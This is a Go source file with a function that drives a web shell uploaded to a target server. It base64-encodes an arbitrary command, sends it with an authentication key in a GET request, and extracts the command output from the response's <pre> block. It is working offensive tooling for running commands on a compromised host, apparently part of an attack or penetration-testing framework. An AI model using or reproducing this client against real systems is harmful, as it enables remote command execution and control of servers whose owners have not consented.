package shell

import (
	"context"
	"encoding/base64"
	"fmt"
	"html"
	"io"
	"net/http"
	"strings"
	"time"
)

// DefaultExecTimeout bounds a single web-shell command. It is deliberately generous: a
// legitimate command may run for a while, so the ceiling exists only to keep an unresponsive
// target from pinning the calling goroutine and its socket forever. There is no operator
// timeout setting to inherit; callers that want a different bound pass their own context.
const DefaultExecTimeout = 60 * time.Second

// ExecuteCommand sends a command to an uploaded web shell and returns the output. ctx bounds
// the request; cancelling it (a client navigating away, or DefaultExecTimeout elapsing) aborts
// the in-flight call rather than leaving it stuck open against a tarpit or dead host.
func ExecuteCommand(ctx context.Context, target, webShell, authKey, command string, client http.Client) (string, error) {
	encodedString := base64.StdEncoding.EncodeToString([]byte(command))
	requestTarget := target + webShell + "?key=" + authKey + "&cmd=" + encodedString

	req, err := http.NewRequestWithContext(ctx, http.MethodGet, requestTarget, nil)
	if err != nil {
		return "", fmt.Errorf("building request: %w", err)
	}
	resp, err := client.Do(req)
	if err != nil {
		return "", fmt.Errorf("request failed: %w", err)
	}
	defer resp.Body.Close()

	bodyBytes, err := io.ReadAll(resp.Body)
	if err != nil {
		return "", fmt.Errorf("reading response: %w", err)
	}
	bodyString := string(bodyBytes)

	lower := strings.ToLower(bodyString)
	preStart := strings.Index(lower, "<pre>")
	preEnd := strings.Index(lower, "</pre>")

	if preStart == -1 || preEnd == -1 || preEnd <= preStart {
		return "", fmt.Errorf("unexpected response from web shell")
	}

	output := html.UnescapeString(bodyString[preStart+len("<pre>") : preEnd])
	if output == "" {
		return "[no output]", nil
	}
	return output, nil
}
